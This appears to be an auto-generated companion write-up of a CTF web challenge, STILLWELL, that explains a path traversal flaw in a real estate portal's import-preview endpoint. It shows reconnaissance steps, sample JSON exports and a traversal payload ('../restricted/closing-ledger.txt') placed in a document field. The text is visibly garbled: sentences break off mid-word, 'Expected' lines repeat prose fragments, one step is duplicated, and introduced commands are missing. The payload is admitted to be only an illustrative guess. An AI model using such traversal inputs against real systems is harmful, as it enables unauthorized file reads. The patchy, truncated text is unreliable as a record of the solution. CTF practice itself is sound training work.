# STILLWELL — Web CTF Write-up

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E81E1201216FFFF3`
> Repository: ushoxa/HI-Cyber-Con-2026-CTF
> Original path: Web/Stillwell Estates/Stillwell Estates.md
> Source: https://github.com/ushoxa/HI-Cyber-Con-2026-CTF/blob/5a244e972dd80965ae1d786de3661c334351a04e/Web/Stillwell%20Estates/Stillwell%20Estates.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** HI Cyber Con 2026 CTF
**Difficulty:** 

## Description

STILLWELL is a boutique real estate brokerage with an agent portal that accepts compressed partner exports and previews property listings before publication. The objective was to locate a restricted closing ledger accidentally left accessible during an acquisition and recover the authorization token stored inside it.

## Concept

The security issue was the trust placed in an attacker-controlled document reference. The application accepted document names from externally supplied partner exports and used them for server-side file access. If such references are not safely normalized and restricted, an attacker can potentially traverse outside the intended document directory and read sensitive files. The important distinction is that Brotli compression was only the transport format. The vulnerability was in how the application handled document paths after decompression.

## Objective

Reproduce the documented solution for STILLWELL — Web CTF Write-up and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 2. Reconnaissance
- 3. Discovering the File Reader
- 3. Discovering the File Reader (command 2)
- 4. Exploitation — Path Traversal

## Tools

file

## Phases

### recon: 2. Reconnaissance

Opening the challenge website revealed a real estate platform with a separate agent portal at: /agency Inspecting the frontend JavaScript at /assets/app.js revealed an interesting API endpoint: POST /api/agency/import/preview The application accepted brokerage exports in Brotli-compressed JSON format (.br). It also provided a sample export at: /assets/sample-export.br After downloading and decompressing the sample, we obtained: The document parameter was particularly interesting because it refer

Documented artifact:
{
  "format": "stillwell.agency-export/1",
  "properties": [
    {
      "title": "Meadow House",
      "neighborhood": "Greenpoint",
      "price": 990000,
      "document": "welcome.txt"
    },
    {
      "title": "Moorland Loft",
      "neighborhood": "Williamsburg",
      "price": 1275000
    }
  ]
}

**Expected:** revealed a real estate platform with a separate agent portal at: /agency Inspecting the frontend JavaScript at /assets/app.

### recon: 3. Discovering the File Reader

We submitted the original sample export to the preview endpoint using: The server returned a successful response containing: This revealed important behavior: the backend reads documents from its filesystem and returns their contents through the preview response. The welcome document also explained that each imported property could reference a supporting document by filename. This made the document field the main attack surface.

Documented artifact:
POST /api/agency/import/preview
Content-Type: application/json
Content-Encoding: br

**Expected:** returned a successful response containing: This revealed important behavior: the backend reads documents from its filesystem and returns their contents through the preview response.

### recon: 3. Discovering the File Reader (command 2)

We submitted the original sample export to the preview endpoint using: The server returned a successful response containing: This revealed important behavior: the backend reads documents from its filesystem and returns their contents through the preview response. The welcome document also explained that each imported property could reference a supporting document by filename. This made the document field the main attack surface.

Documented artifact:
{
  "status": "preview_ready",
  "count": 2,
  "sample": [
    {
      "title": "Meadow House",
      "document": {
        "name": "welcome.txt",
        "excerpt": "STILLWELL PARTNER DOCUMENT LIBRARY..."
      }
    }
  ]
}

**Expected:** returned a successful response containing: This revealed important behavior: the backend reads documents from its filesystem and returns their contents through the preview response.

### exploitation: 4. Exploitation — Path Traversal

The weakness involved user-controlled document filenames being passed to a server-side file reader. If the application does not properly restrict the resolved file path to its intended document directory, relative paths containing ../ can potentially escape that directory. For example, a modified export could contain: The path shown here is an illustrative candidate; the exact successful path was not retained in the available logs.* The modified JSON must be Brotli-compressed before submission.

Documented artifact:
{
  "format": "stillwell.agency-export/1",
  "properties": [
    {
      "title": "Test Property",
      "neighborhood": "Greenpoint",
      "price": 990000,
      "document": "../restricted/closing-ledger.txt"
    }
  ]
}

**Expected:** shown here is an illustrative candidate; the exact successful path was not retained in the available logs.

## Source

- Repository: `ushoxa/HI-Cyber-Con-2026-CTF`
- Path: `Web/Stillwell Estates/Stillwell Estates.md`
- Commit: `5a244e972dd80965ae1d786de3661c334351a04e`
- URL: https://github.com/ushoxa/HI-Cyber-Con-2026-CTF/blob/5a244e972dd80965ae1d786de3661c334351a04e/Web/Stillwell%20Estates/Stillwell%20Estates.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
